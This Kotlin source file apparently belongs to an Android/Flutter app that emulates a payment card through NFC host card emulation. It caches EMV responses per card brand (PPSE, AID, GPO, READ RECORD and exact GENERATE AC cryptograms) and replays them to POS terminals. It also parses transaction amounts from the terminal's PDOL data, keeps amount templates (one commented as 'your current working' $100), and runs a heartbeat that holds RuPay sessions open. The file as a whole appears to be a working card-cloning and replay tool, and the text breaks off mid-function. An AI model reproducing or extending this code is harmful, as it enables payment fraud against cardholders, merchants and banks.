package com.example.pos_command_reader

import android.nfc.cardemulation.HostApduService
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.util.Log
import io.flutter.plugin.common.MethodChannel
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicReference
import java.util.concurrent.ConcurrentHashMap
import java.util.Timer
import java.util.TimerTask
import java.util.concurrent.Executors
import java.util.concurrent.ScheduledExecutorService
import kotlin.math.min

class EMVHCEService : HostApduService() {

    companion object {
        private val HEX_ARRAY = "0123456789ABCDEF".toCharArray()
        private const val TAG = "EMVHCEService"
        private var methodChannel: MethodChannel? = null
        private val responseCache = ConcurrentHashMap<String, String>()
        private val currentResponse = AtomicReference<String>("6A82")
        private val responseLatch = AtomicReference<CountDownLatch?>(null)

        // Enhanced transaction state tracking
        private var transactionActive = false
        private var ppseResponded = false
        private var aidResponded = false
        private var gpoResponded = false
        private var lastCommandTime = 0L
        private const val TRANSACTION_TIMEOUT = 300000L // 5 minutes

        // Command sequence tracking
        private var commandSequence = 0
        private var lastCommand = ""
        private var duplicateCommandCount = 0

        // ENHANCED: Multi-layer deactivation prevention
        private var detectedCardType: String? = null
        private var preventDeactivation = false
        private var forceStayActive = false // NEW: Nuclear option for persistent connection
        private var antiDeactivationTimer: Timer? = null // NEW: Heartbeat timer

        // AID patterns for different card types
        private val VISA_AID_PATTERNS = listOf(
            "A00000000310",
            "A000000003101",
            "A0000000031010"
        )

        private val RUPAY_AID_PATTERNS = listOf(
            "A000000524",
            "A0000005241010",
            "A0000005241011",
            "A0000005241020"
        )

        private val MASTERCARD_AID_PATTERNS = listOf(
            "A000000004",
            "A0000000041010",
            "A0000000042203",
            "A0000000043060",
            "A0000000043010"
        )

        private var currentTransactionId: String? = null
        private var transactionAmount: String? = null
        private var merchantName: String? = ""
        private var isTransactionMode = false
        private var transactionStartTime = 0L
        private val transactionCommands = mutableListOf<Map<String, Any>>()
        private var expectedTransactionFlow = mutableListOf<String>()

        private var detectedAmount: String? = null
        private var detectedCurrency: String? = null
        private var detectedTerminalData: Map<String, String>? = null
        private var posInitiatedTransaction = false
        private var dynamicTransactionMode = false

        private var connectionStabilityMode = false
        private var commandSequenceActive = false
        private var transactionInProgress = false
        private var stabilityTimer: Timer? = null
        private const val CONNECTION_TIMEOUT = 30000L
        private const val HEARTBEAT_INTERVAL = 1000L

        private val AMOUNT_TEMPLATES = mapOf(
            "0.01" to "000000000001",    // $0.01
            "0.50" to "000000000050",    // $0.50
            "1.00" to "000000000100",    // $1.00
            "2.00" to "000000000200",    // $2.00
            "5.00" to "000000000500",    // $5.00
            "10.00" to "000000001000",   // $10.00
            "15.00" to "000000001500",   // $15.00
            "20.00" to "000000002000",   // $20.00
            "25.00" to "000000002500",   // $25.00
            "30.00" to "000000003000",   // $30.00
            "40.00" to "000000004000",   // $40.00
            "50.00" to "000000005000",   // $50.00
            "75.00" to "000000007500",   // $75.00
            "100.00" to "000000010000",  // $100.00 (your current working)
            "150.00" to "000000015000",  // $150.00
            "200.00" to "000000020000",  // $200.00
            "250.00" to "000000025000",  // $250.00
            "300.00" to "000000030000",  // $300.00
            "500.00" to "000000050000",  // $500.00
            "1000.00" to "000000100000", // $1000.00
        )

        fun setMethodChannel(channel: MethodChannel) {
            methodChannel = channel
            Log.d(TAG, "Method channel set")
        }

        fun setLastResponse(response: String) {
            currentResponse.set(response)
            responseLatch.get()?.countDown()
        }

        fun initializeVisaMode() {
            Log.d(TAG, "🔧 Initializing VISA mode...")

            // Set VISA-specific configurations
            detectedCardType = "VISA"
            preventDeactivation = false
            forceStayActive = false

            // Enable VISA-specific features
            enableUniversalConnectionStability()

            Log.d(TAG, "✅ VISA mode initialized")
        }

        fun initializeMasterCardMode() {
            Log.d(TAG, "🔧 Initializing MasterCard mode...")

            // Set MasterCard-specific configurations
            detectedCardType = "MASTERCARD"
            preventDeactivation = false
            forceStayActive = false

            // Enable MasterCard-specific features
            enableUniversalConnectionStability()

            Log.d(TAG, "✅ MasterCard mode initialized")
        }

        fun initializeRuPayMode() {
            Log.d(TAG, "🔧 Initializing RuPay mode...")

            // Set RuPay-specific configurations (your existing working logic)
            detectedCardType = "RUPAY"
            preventDeactivation = true
            forceStayActive = true

            // Enable RuPay-specific protection
            startAntiDeactivationHeartbeat()
            enableUniversalConnectionStability()

            Log.d(TAG, "✅ RuPay mode initialized with deactivation protection")
        }

        fun setCardConfiguration(config: Map<String, Any>) {
            try {
                val cardType = config["cardType"] as? String
                val responseCount = config["responseCount"] as? Int
                val hasRequiredCommands = config["hasRequiredCommands"] as? Boolean
                val initSource = config["initializationSource"] as? String

                Log.d(TAG, "🔧 Setting card configuration:")
                Log.d(TAG, "  Card Type: $cardType")
                Log.d(TAG, "  Response Count: $responseCount")
                Log.d(TAG, "  Has Required Commands: $hasRequiredCommands")
                Log.d(TAG, "  Initialization Source: $initSource")

                // Apply configuration
                if (cardType != null) {
                    detectedCardType = cardType
                }

                // Configure based on initialization source
                if (initSource == "POS_MODE_STARTUP") {
                    // This mimics what EMV reader does
                    when (cardType) {
                        "VISA" -> initializeVisaMode()
                        "MASTERCARD" -> initializeMasterCardMode()
                        "RUPAY" -> initializeRuPayMode()
                    }
                }

                Log.d(TAG, "✅ Card configuration applied successfully")

            } catch (e: Exception) {
                Log.e(TAG, "❌ Failed to set card configuration: $e")
                throw e
            }
        }

        fun clearResponseCache() {
            responseCache.clear()
            detectedCardType = null
            preventDeactivation = false
            forceStayActive = false
            stopAntiDeactivationHeartbeat()
            transactionActive = false
            commandSequence = 0
            Log.d(TAG, "Response cache cleared - HCE effectively disabled")
        }

        fun updateResponseCache(responses: Map<String, Any>) {
            responseCache.clear()

            val cardType = responses["CARD_TYPE"]?.toString() ?: "UNKNOWN"
            detectedCardType = cardType

            // Enhanced: Enable protection only for RuPay (unchanged)
            if (cardType == "RUPAY") {
                preventDeactivation = true
                forceStayActive = true
                startAntiDeactivationHeartbeat()
                Log.d(TAG, "🔒 RuPay: IMMEDIATE deactivation protection enabled")
            } else {
                preventDeactivation = false
                forceStayActive = false
                stopAntiDeactivationHeartbeat()
                Log.d(TAG, "🔓 ${cardType}: Standard deactivation behavior")
            }

            Log.d(TAG, "💳 Updating cache for $cardType card")
            Log.d(TAG, "🔒 Protection layers: prevent=$preventDeactivation, force=$forceStayActive")

            var exactACCount = 0

            responses.forEach { (key, value) ->
                val responseValue = value.toString()
                when {
                    key == "PPSE" -> {
                        responseCache["00A404000E325041592E5359532E444446303100"] = responseValue
                        Log.d(TAG, "✅ PPSE cached")
                    }
                    key == "AID" -> {
                        when (cardType) {
                            "RUPAY" -> {
                                responseCache["00A4040008A000000524101000"] = responseValue
                                responseCache["00A4040008A000000524101100"] = responseValue
                                responseCache["00A4040008A000000524102000"] = responseValue
                                Log.d(TAG, "✅ RuPay AID cached")
                            }
                            "MASTERCARD" -> {
                                responseCache["00A4040007A000000004101000"] = responseValue
                                responseCache["00A4040007A000000004220300"] = responseValue
                                responseCache["00A4040007A000000004306000"] = responseValue
                                responseCache["00A4040007A000000004301000"] = responseValue
                                Log.d(TAG, "✅ MasterCard AID cached")
                            }
                            else -> {
                                responseCache["00A4040007A000000003101000"] = responseValue
                                Log.d(TAG, "✅ Visa AID cached")
                            }
                        }
                    }
                    key == "GPO" -> {
                        responseCache["GPO_PATTERN"] = responseValue
                        Log.d(TAG, "✅ GPO cached for $cardType")

                        // CRITICAL FIX: Add pattern matching for GPO
                        responseCache["80A8"] = responseValue
                    }
                    key.startsWith("EXACT_") -> {
                        val pattern = key.substring("EXACT_".length)
                        responseCache[pattern] = responseValue
                        exactACCount++
                        Log.d(TAG, "✅ EXACT GENERATE AC: $pattern -> ${responseValue.substring(0, 16)}...")
                    }
                    key.startsWith("GENERATE_AC_") -> {
                        // Store exact responses with appropriate patterns
                        when (key) {
                            "GENERATE_AC_AAC" -> {
                                responseCache["80AE9000"] = responseValue
                                Log.d(TAG, "✅ EXACT AAC: 80AE9000")
                            }
                            "GENERATE_AC_ARQC" -> {
                                responseCache["80AE1000"] = responseValue
                                Log.d(TAG, "✅ EXACT ARQC: 80AE1000")
                            }
                            "GENERATE_AC_TC" -> {
                                responseCache["80AE5000"] = responseValue
                                Log.d(TAG, "✅ EXACT TC: 80AE5000")
                            }
                            "GENERATE_AC_PRIMARY" -> {
                                responseCache["80AE"] = responseValue
                                Log.d(TAG, "✅ EXACT PRIMARY: 80AE")
                            }
                        }
                        exactACCount++
                    }
                    else -> {
                        // CRITICAL FIX: Handle READ RECORD commands properly
                        if (key.startsWith("READ_RECORD") || key.startsWith("READ_record")) {
                            val command = getReadRecordCommand(key)
                            if (command != null) {
                                responseCache[command] = responseValue
                                Log.d(TAG, "✅ READ RECORD cached: $key -> $command")
                            }
                        }
                    }
                }
            }

            Log.d(TAG, "🚀 Cache ready: ${responseCache.size} commands for $cardType")

            // Debug: Print READ RECORD commands in cache
            Log.d(TAG, "📋 READ RECORD commands in cache:")

            if (cardType == "MASTERCARD") {
                Log.d(TAG, "🔐 MasterCard GENERATE AC patterns: $exactACCount cached")
                Log.d(TAG, "📋 Available patterns: ${responseCache.keys.filter { it.startsWith("80AE") }.joinToString(", ")}")
            }

            responseCache.forEach { (command, response) ->
                if (command.startsWith("00B2")) {
                    Log.d(TAG, "  $command -> ${response.substring(0, minOf(20, response.length))}...")
                }
            }
        }

        fun enableDynamicMode() {
            dynamicTransactionMode = true
            posInitiatedTransaction = false
            detectedAmount = null
            detectedCurrency = null
            detectedTerminalData = null

            Log.d(TAG, "🔄 DYNAMIC MODE ENABLED - Waiting for POS amount detection")

            // Notify Flutter about dynamic mode activation
            Handler(Looper.getMainLooper()).post {
                try {
                    methodChannel?.invokeMethod("onDynamicModeEnabled", mapOf(
                        "timestamp" to System.currentTimeMillis(),
                        "cardType" to detectedCardType
                    ))
                } catch (e: Exception) {
                    Log.e(TAG, "Error notifying Flutter about dynamic mode: $e")
                }
            }
        }

        private fun processGPOWithFixedAmountDetection(gpoCommand: String): String? {
            if (!dynamicTransactionMode) return null

            try {
                Log.d(TAG, "🔍 ENHANCED DYNAMIC AMOUNT DETECTION STARTING")
                Log.d(TAG, "🔍 GPO Command: ${gpoCommand.substring(0, min(40, gpoCommand.length))}...")

                // Validate GPO command format
                if (gpoCommand.length < 12 || !gpoCommand.startsWith("80A8")) {
                    Log.w(TAG, "⚠️ Invalid GPO format")
                    return null
                }

                // Extract PDOL data section
                val pdolDataHex = extractPDOLDataFixed(gpoCommand)
                if (pdolDataHex.isEmpty()) {
                    Log.w(TAG, "⚠️ No PDOL data found")
                    return null
                }

                Log.d(TAG, "🔍 PDOL Data: $pdolDataHex")

                // Try multiple amount detection methods
                val detectedAmount = detectAmountFromPDOL(pdolDataHex)

                if (detectedAmount != null) {
                    val (amountHex, currencyHex) = detectedAmount

                    Log.d(TAG, "💰 AMOUNT DETECTION SUCCESS!")
                    Log.d(TAG, "💰 Raw Amount Hex: $amountHex")
                    Log.d(TAG, "💰 Currency Hex: $currencyHex")

                    // Parse and format the amount
                    val amountValue = parseAmountFixed(amountHex)
                    val currencyCode = currencyHex ?: "840" // Default USD
                    val formattedAmount = formatAmountFixed(amountValue, currencyCode)

                    Log.d(TAG, "💰 Parsed Amount: $amountValue cents")
                    Log.d(TAG, "💰 Formatted: $formattedAmount")
                    Log.d(TAG, "💰 Currency: ${getCurrencyName(currencyCode)}")

                    if (amountValue > 0) {
                        this.detectedAmount = amountHex
                        detectedCurrency = currencyCode
                        posInitiatedTransaction = true

                        // NEW: Store formatted amount for template lookup
                        val formattedForTemplate = formatDetectedAmount(amountValue)
                        Log.d(TAG, "💰 Template Format: $formattedForTemplate")

                        // Auto-start transaction with dynamic amount
                        startTransactionWithDetectedAmount(formattedAmount, currencyCode, formattedForTemplate)
                        return amountHex
                    }
                }

                Log.w(TAG, "⚠️ No valid amount detected")
                return null

            } catch (e: Exception) {
                Log.e(TAG, "❌ Amount detection error: $e")
                e.printStackTrace()
                return null
            }
        }

        private fun detectAmountFromPDOL(pdolData: String): Pair<String, String?>? {
            Log.d(TAG, "🔍 Trying multiple detection strategies...")

            // Strategy 1: Common PDOL structure analysis
            val strategy1 = detectAmountStrategy1(pdolData)
            if (strategy1 != null) {
                Log.d(TAG, "✅ Strategy 1 success: ${strategy1.first}")
                return strategy1
            }

            // Strategy 2: Pattern-based amount detection
            val strategy2 = detectAmountStrategy2(pdolData)
            if (strategy2 != null) {
                Log.d(TAG, "✅ Strategy 2 success: ${strategy2.first}")
                return strategy2
            }

            // Strategy 3: Positional scanning
            val strategy3 = detectAmountStrategy3(pdolData)
            if (strategy3 != null) {
                Log.d(TAG, "✅ Strategy 3 success: ${strategy3.first}")
                return strategy3
            }

            // Strategy 4: Brute force scanning
            val strategy4 = detectAmountStrategy4(pdolData)
            if (strategy4 != null) {
                Log.d(TAG, "✅ Strategy 4 success: ${strategy4.first}")
                return strategy4
            }

            Log.w(TAG, "❌ All detection strategies failed")
            return null
        }

        private fun detectAmountStrategy1(data: String): Pair<String, String?>? {
            try {
                Log.d(TAG, "🔍 Strategy 1: Common PDOL structure")

                // FIXED: Try multiple common PDOL structures
                val commonStructures = listOf(
                    // Structure 1: [TTQ:4][Amount:6][AmtOther:6][Country:2][TVR:5][Currency:2][Date:3][Type:1][UN:4]
                    Pair(8, 20),   // Amount at position 4-9 (bytes 2-7 in hex: positions 8-19)
                    // Structure 2: [Amount:6][Currency:2][Other fields...]
                    Pair(0, 12),   // Amount at start
                    // Structure 3: [Header:2][Amount:6][Other fields...]
                    Pair(4, 16),   // Amount after 2-byte header
                    // Structure 4: Compact structure [Amount:4][Currency:2][Other...]
                    Pair(0, 8),    // 4-byte amount at start
                )

                for ((startPos, endPos) in commonStructures) {
                    if (data.length >= endPos) {
                        val amountHex = data.substring(startPos, endPos)

                        Log.d(TAG, "🔍 S1 Testing amount candidate: $amountHex at position $startPos")

                        if (isValidAmountFixed(amountHex)) {
                            // Try to find currency near this position
                            val currencyHex = findCurrencyNear(data, startPos)
                            Log.d(TAG, "🔍 S1 Found valid amount: $amountHex, currency: $currencyHex")
                            return Pair(amountHex, currencyHex)
                        }
                    }
                }

            } catch (e: Exception) {
                Log.e(TAG, "❌ Strategy 1 error: $e")
            }

            return null
        }

        private fun detectAmountStrategy2(data: String): Pair<String, String?>? {
            try {
                Log.d(TAG, "🔍 Strategy 2: Enhanced pattern-based detection")

                // FIXED: Scan for both 6-byte and 4-byte patterns with better validation
                val patternLengths = listOf(12, 8) // 6-byte and 4-byte amounts

                for (length in patternLengths) {
                    for (i in 0 until data.length - (length - 1) step 2) {
                        val candidate = data.substring(i, i + length)

                        Log.d(TAG, "🔍 S2 Testing ${length/2}-byte candidate at position $i: $candidate")

                        if (isValidAmountFixed(candidate)) {
                            Log.d(TAG, "🔍 S2 Found valid amount at position $i: $candidate")

                            // Look for currency near this position
                            val currency = findCurrencyNear(data, i)
                            return Pair(candidate, currency)
                        }
                    }
                }

            } catch (e: Exception) {
                Log.e(TAG, "❌ Strategy 2 error: $e")
            }

            return null
        }

        private fun detectAmountStrategy3(data: String): Pair<String, String?>? {
            try {
                Log.d(TAG, "🔍 Strategy 3: Positional scanning")

                // Try common positions where amounts appear
                val positions = listOf(0, 8, 16, 24, 32, 4, 12, 20, 28)

                for (pos in positions) {
                    if (pos + 12 <= data.length) {
                        val candidate = data.substring(pos, pos + 12)

                        if (isValidAmountFixed(candidate)) {
                            Log.d(TAG, "🔍 S3 Amount at position $pos: $candidate")
                            return Pair(candidate, null)
                        }
                    }
                }

            } catch (e: Exception) {
                Log.e(TAG, "❌ Strategy 3 error: $e")
            }

            return null
        }

        private fun detectAmountStrategy4(data: String): Pair<String, String?>? {
            try {
                Log.d(TAG, "🔍 Strategy 4: Brute force scanning")

                // Try every possible position
                for (i in 0 until data.length - 7 step 2) {
                    // Try 6-byte amount
                    if (i + 12 <= data.length) {
                        val candidate6 = data.substring(i, i + 12)
                        if (looksLikeAmountFixed(candidate6)) {
                            Log.d(TAG, "🔍 S4 6-byte candidate at $i: $candidate6")
                            return Pair(candidate6, null)
                        }
                    }

                    // Try 4-byte amount
                    if (i + 8 <= data.length) {
                        val candidate4 = data.substring(i, i + 8)
                        if (looksLikeAmountFixed(candidate4)) {
                            Log.d(TAG, "🔍 S4 4-byte candidate at $i: $candidate4")
                            return Pair(candidate4, null)
                        }
                    }
                }

            } catch (e: Exception) {
                Log.e(TAG, "❌ Strategy 4 error: $e")
            }

            return null
        }

        private fun isValidAmountFixed(amountHex: String): Boolean {
            try {
                if (amountHex.length != 12 && amountHex.length != 8) return false

                // Must not be all zeros
                if (amountHex.all { it == '0' }) return false

                // Must not be all Fs
                if (amountHex.all { it.uppercaseChar() == 'F' }) return false

                // Parse and validate range
                val amount = parseAmountFixed(amountHex)

                // FIXED: Reasonable range for real transactions: 1 cent to $50,000.00
                val isValid = amount in 1..5000000

                Log.d(TAG, "🔍 Amount validation: $amountHex → $amount cents → ${if (isValid) "VALID" else "INVALID"}")

                return isValid

            } catch (e: Exception) {
                Log.d(TAG, "🔍 Amount validation failed for $amountHex: $e")
                return false
            }
        }

        private fun looksLikeAmountFixed(hex: String): Boolean {
            try {
                // Basic pattern checks
                if (hex.length < 8) return false
                if (hex.all { it == '0' }) return false
                if (hex.all { it.uppercaseChar() == 'F' }) return false

                // Must have reasonable variation
                val uniqueChars = hex.toSet().size
                if (uniqueChars < 2) return false

                // Try parsing
                val amount = parseAmountFixed(hex)

                // FIXED: More realistic amount range for real transactions
                return amount in 1..1000000

            } catch (e: Exception) {
                return false
            }
        }

        private fun parseAmountFixed(amountHex: String): Long {
            try {
                Log.d(TAG, "🔍 Parsing amount: $amountHex")

                return when (amountHex.length) {
                    8 -> {
                        // 4-byte binary amount - Direct conversion
                        val result = amountHex.toLong(16)
                        Log.d(TAG, "🔍 4-byte binary: $result cents")
                        result
                    }
                    12 -> {
                        // 6-byte BCD amount - CORRECT BCD PARSING WITH PROPER SCALING
                        var result = 0L

                        // Parse as BCD but treat as dollars.cents representation
                        for (i in 0 until 6) {
                            val bytePos = i * 2
                            val byteHex = amountHex.substring(bytePos, bytePos + 2)
                            val byteValue = byteHex.toInt(16)

                            // Check if valid BCD
                            val tens = (byteValue and 0xF0) shr 4
                            val ones = byteValue and 0x0F

                            if (tens > 9 || ones > 9) {
                                // Not valid BCD, treat as direct hex representing cents
                                Log.d(TAG, "🔍 Not BCD, using direct hex conversion")
                                val directResult = amountHex.toLong(16)
                                Log.d(TAG, "🔍 Direct hex conversion: $directResult cents")
                                return directResult
                            }

                            result = result * 100 + tens * 10 + ones
                        }

                        // EMV tag 9F02 is in minor currency units (cents)
                        // e.g. 000000000050 BCD = 50 cents = $0.50
                        Log.d(TAG, "🔍 6-byte BCD: $result cents")
                        result
                    }
                    else -> {
                        // Try direct hex conversion for other lengths
                        val result = amountHex.toLong(16)
                        Log.d(TAG, "🔍 Direct hex: $result cents")
                        result
                    }
                }
            } catch (e: Exception) {
                Log.e(TAG, "❌ Amount parsing failed for $amountHex: $e")
                return 0L
            }
        }

        private fun isValidCurrencyFixed(currencyHex: String): Boolean {
            try {
                if (currencyHex.length != 4) return false

                // Handle both formats: "840" and "0840"
                val code = if (currencyHex.startsWith("0")) {
                    currencyHex.substring(1).toInt(16)
                } else {
                    currencyHex.toInt(16)
                }

                // Valid ISO currency codes
                val validCurrencies = setOf(
                    840,  // USD - US Dollar
                    978,  // EUR - Euro
                    826,  // GBP - British Pound
                    356,  // INR - Indian Rupee
                    392,  // JPY - Japanese Yen
                    156,  // CNY - Chinese Yuan
                    124,  // CAD - Canadian Dollar
                    36,   // AUD - Australian Dollar
                    986,  // BRL - Brazilian Real
                    784,  // AED - UAE Dirham
                )

                val isValid = code in validCurrencies
                Log.d(TAG, "🔍 Currency validation: $currencyHex → $code → ${if (isValid) "VALID" else "INVALID"}")

                return isValid
            } catch (e: Exception) {
                Log.d(TAG, "🔍 Currency validation failed for $currencyHex: $e")
                return false
            }
        }

        private fun findCurrencyNear(data: String, amountPos: Int): String? {
            try {
                // More comprehensive currency search positions
                val searchPositions = listOf(
                    amountPos + 12,     // After 6-byte amount
                    amountPos + 8,      // After 4-byte amount
                    amountPos - 4,      // Before amount
                    amountPos + 16,     // Skip some fields after amount
                    amountPos - 8,      // Further before amount
                    data.length - 4,    // End of data
                    data.length - 8,    // Near end of data
                )

                for (pos in searchPositions) {
                    if (pos >= 0 && pos + 4 <= data.length) {
                        val candidate = data.substring(pos, pos + 4)
                        if (isValidCurrencyFixed(candidate)) {
                            Log.d(TAG, "🔍 Currency found at position $pos: $candidate")
                            return candidate
                        }
                    }
                }

                // If no currency found, assume USD (most common)
                Log.d(TAG, "🔍 No currency found, defaulting to USD (0840)")
                return "0840"

            } catch (e: Exception) {
                Log.e(TAG, "❌ Currency search error: $e")
            }

            return "0840" // Default to USD
        }

        private fun formatAmountFixed(amountInCents: Long, currencyCode: String): String {
            return try {
                val currencyInfo = getCurrencyInfo(currencyCode)
                val currencyName = currencyInfo.first
                val decimalPlaces = currencyInfo.second

                val formattedValue = when (decimalPlaces) {
                    0 -> amountInCents.toString() // JPY, etc.
                    2 -> {
                        val dollars = amountInCents / 100
                        val cents = amountInCents % 100
                        "$dollars.${cents.toString().padStart(2, '0')}"
                    }
                    3 -> {
                        val major = amountInCents / 1000
                        val minor = amountInCents % 1000
                        "$major.${minor.toString().padStart(3, '0')}"
                    }
                    else -> {
                        val divisor = Math.pow(10.0, decimalPlaces.toDouble()).toLong()
                        val major = amountInCents / divisor
                        val minor = amountInCents % divisor
                        "$major.${minor.toString().padStart(decimalPlaces, '0')}"
                    }
                }

                Log.d(TAG, "💰 Formatted amount: $amountInCents cents → $formattedValue $currencyName")
                formattedValue

            } catch (e: Exception) {
                Log.e(TAG, "❌ Amount formatting error: $e")
                amountInCents.toString()
            }
        }

        private fun extractPDOLDataFixed(gpoCommand: String): String {
            try {
                // GPO format: 80A8[P1][P2][Lc][Data][Le?]
                if (gpoCommand.length < 12) return ""

                val lcHex = gpoCommand.substring(8, 10)
                val lc = lcHex.toInt(16)

                Log.d(TAG, "🔍 GPO Lc: $lcHex ($lc bytes)")

                if (lc <= 0 || gpoCommand.length < 10 + (lc * 2)) {
                    Log.w(TAG, "⚠️ Invalid Lc or insufficient data")
                    return ""
                }

                // Extract the data portion
                val dataStartPos = 10
                val dataEndPos = 10 + (lc * 2)
                val rawData = gpoCommand.substring(dataStartPos, dataEndPos)

                Log.d(TAG, "🔍 Raw GPO Data: $rawData")

                // Handle constructed data (starts with 83)
                if (rawData.startsWith("83")) {
                    if (rawData.length >= 4) {
                        val innerLengthHex = rawData.substring(2, 4)
                        val innerLength = innerLengthHex.toInt(16)

                        Log.d(TAG, "🔍 Constructed data, inner length: $innerLength")

                        if (rawData.length >= 4 + (innerLength * 2)) {
                            val actualData = rawData.substring(4, 4 + (innerLength * 2))
                            Log.d(TAG, "🔍 Extracted constructed data: $actualData")
                            return actualData
                        }
                    }
                }

                // Return raw data if not constructed
                return rawData

            } catch (e: Exception) {
                Log.e(TAG, "❌ PDOL extraction error: $e")
                return ""
            }
        }

        private fun getCurrencyInfo(currencyCode: String): Pair<String, Int> {
            // Remove leading zeros if present
            val cleanCode = currencyCode.removePrefix("0")

            return when (cleanCode.toUpperCase()) {
                "840" -> Pair("USD", 2)
                "978" -> Pair("EUR", 2)
                "826" -> Pair("GBP", 2)
                "356" -> Pair("INR", 2)
                "392" -> Pair("JPY", 0)
                "156" -> Pair("CNY", 2)
                "124" -> Pair("CAD", 2)
                "36" -> Pair("AUD", 2)
                "986" -> Pair("BRL", 2)
                "784" -> Pair("AED", 2)
                else -> Pair("USD", 2) // Default to USD
            }
        }

        private fun getCurrencyName(currencyCode: String): String {
            return getCurrencyInfo(currencyCode).first
        }

        private fun startTransactionWithDetectedAmount(amount: String, currency: String, templateAmount: String) {
            val transactionId = "DYN_${System.currentTimeMillis()}"
            val merchantName = "Dynamic POS Terminal"

            currentTransactionId = transactionId
            transactionAmount = amount
            this.merchantName = merchantName
            isTransactionMode = true
            transactionStartTime = System.currentTimeMillis()
            transactionCommands.clear()

            val currencyName = getCurrencyName(currency)

            Log.d(TAG, "🏦 ENHANCED DYNAMIC TRANSACTION AUTO-STARTED")
            Log.d(TAG, "🏦 ID: $transactionId")
            Log.d(TAG, "🏦 Amount: $amount $currencyName")
            Log.d(TAG, "🏦 Template Amount: $templateAmount")
            Log.d(TAG, "🏦 Currency: $currency")
            Log.d(TAG, "🏦 Merchant: $merchantName")
            Log.d(TAG, "🏦 Template Available: ${AMOUNT_TEMPLATES.containsKey(templateAmount)}")

            // Notify Flutter about dynamic amount detection with template info
            Handler(Looper.getMainLooper()).post {
                try {
                    methodChannel?.invokeMethod("onDynamicAmountDetected", mapOf(
                        "transactionId" to transactionId,
                        "amount" to amount,
                        "currency" to currency,
                        "currencyName" to currencyName,
                        "merchantName" to merchantName,
                        "templateAmount" to templateAmount,
                        "templateAvailable" to AMOUNT_TEMPLATES.containsKey(templateAmount),
                        "autoDetected" to true,
                        "detectionType" to "enhanced_template",
                        "timestamp" to System.currentTimeMillis()
                    ))
                } catch (e: Exception) {
                    Log.e(TAG, "Error notifying Flutter: $e")
                }
            }
        }

        fun startTransaction(transactionId: String, amount: String, merchant: String) {
            currentTransactionId = transactionId
            transactionAmount = amount
            merchantName = merchant
            isTransactionMode = true
            transactionStartTime = System.currentTimeMillis()
            transactionCommands.clear()

            // Set expected flow based on card type
            expectedTransactionFlow = when (detectedCardType) {
                "VISA" -> mutableListOf("PPSE", "AID", "GPO", "READ_RECORD", "GENERATE_AC")
                "MASTERCARD" -> mutableListOf("PPSE", "AID", "GPO", "READ_RECORD", "GENERATE_AC")
                "RUPAY" -> mutableListOf("PPSE", "AID", "GPO", "READ_RECORD")
                else -> mutableListOf("PPSE", "AID", "GPO", "READ_RECORD")
            }

            Log.d(TAG, "🏦 TRANSACTION STARTED")
            Log.d(TAG, "🏦 ID: $transactionId")
            Log.d(TAG, "🏦 Amount: $amount")
            Log.d(TAG, "🏦 Merchant: $merchant")
            Log.d(TAG, "🏦 Card Type: $detectedCardType")
            Log.d(TAG, "🏦 Expected Flow: ${expectedTransactionFlow.joinToString(" → ")}")

            // Notify Flutter about transaction start
            Handler(Looper.getMainLooper()).post {
                try {
                    methodChannel?.invokeMethod("onTransactionStarted", mapOf(
                        "transactionId" to transactionId,
                        "amount" to amount,
                        "merchant" to merchant,
                        "cardType" to detectedCardType,
                        "timestamp" to System.currentTimeMillis()
                    ))
                } catch (e: Exception) {
                    Log.e(TAG, "Error notifying Flutter about transaction start: $e")
                }
            }
        }

        fun endTransaction(status: String, reason: String = "") {
            if (!isTransactionMode) return

            val duration = System.currentTimeMillis() - transactionStartTime
            val commandCount = transactionCommands.size

            Log.d(TAG, "🏦 TRANSACTION ENDED")
            Log.d(TAG, "🏦 Status: $status")
            Log.d(TAG, "🏦 Duration: ${duration}ms")
            Log.d(TAG, "🏦 Commands: $commandCount")
            Log.d(TAG, "🏦 Reason: $reason")

            // Notify Flutter about transaction end
            Handler(Looper.getMainLooper()).post {
                try {
                    methodChannel?.invokeMethod("onTransactionCompleted", mapOf(
                        "transactionId" to currentTransactionId,
                        "status" to status,
                        "duration" to duration,
                        "commandCount" to commandCount,
                        "commands" to transactionCommands.toList(),
                        "reason" to reason,
                        "timestamp" to System.currentTimeMillis()
                    ))
                } catch (e: Exception) {
                    Log.e(TAG, "Error notifying Flutter about transaction end: $e")
                }
            }

            // Reset transaction state
            currentTransactionId = null
            transactionAmount = null
            merchantName = null
            isTransactionMode = false
            transactionCommands.clear()
            expectedTransactionFlow.clear()
        }

        private fun logTransactionCommand(command: String, response: String, processingTime: Long) {
            if (!isTransactionMode) return

            val commandType = getCommandType(command)
            val commandData = mapOf(
                "command" to command,
                "response" to response,
                "type" to commandType,
                "timestamp" to System.currentTimeMillis(),
                "processingTime" to processingTime,
                "sequence" to (transactionCommands.size + 1)
            )

            transactionCommands.add(commandData)

            Log.d(TAG, "🏦 CMD #${transactionCommands.size}: $commandType")
            Log.d(TAG, "🏦 Processing: ${processingTime}ms")

            // Check if this completes expected flow
            checkTransactionProgress(commandType)
        }

        private fun checkTransactionProgress(commandType: String) {
            val progressMap = mapOf(
                "PPSE" to "PPSE",
                "AID" to "AID",
                "GPO" to "GPO",
                "READ_RECORD" to "READ_RECORD",
                "GENERATE_AC" to "GENERATE_AC"
            )

            val flowStep = progressMap[commandType]
            if (flowStep != null && expectedTransactionFlow.contains(flowStep)) {
                expectedTransactionFlow.remove(flowStep)

                Log.d(TAG, "🏦 PROGRESS: $flowStep completed")
                Log.d(TAG, "🏦 Remaining: ${expectedTransactionFlow.joinToString(", ")}")

                // Notify Flutter about progress
                Handler(Looper.getMainLooper()).post {
                    try {
                        methodChannel?.invokeMethod("onTransactionProgress", mapOf(
                            "transactionId" to currentTransactionId,
                            "completedStep" to flowStep,
                            "remainingSteps" to expectedTransactionFlow.toList(),
                            "progress" to ((transactionCommands.size.toFloat() / (transactionCommands.size + expectedTransactionFlow.size)) * 100).toInt()
                        ))
                    } catch (e: Exception) {
                        Log.e(TAG, "Error notifying Flutter about progress: $e")
                    }
                }

                // Check if transaction is complete
                if (expectedTransactionFlow.isEmpty()) {
                    Log.d(TAG, "🏦 TRANSACTION FLOW COMPLETED!")
                    endTransaction("COMPLETED", "All expected commands processed")
                }
            }
        }

        private fun startAntiDeactivationHeartbeat() {
            stopAntiDeactivationHeartbeat() // Stop any existing timer

            antiDeactivationTimer = Timer("AntiDeactivationHeartbeat", true)
            antiDeactivationTimer?.scheduleAtFixedRate(object : TimerTask() {
                override fun run() {
                    if (forceStayActive) {
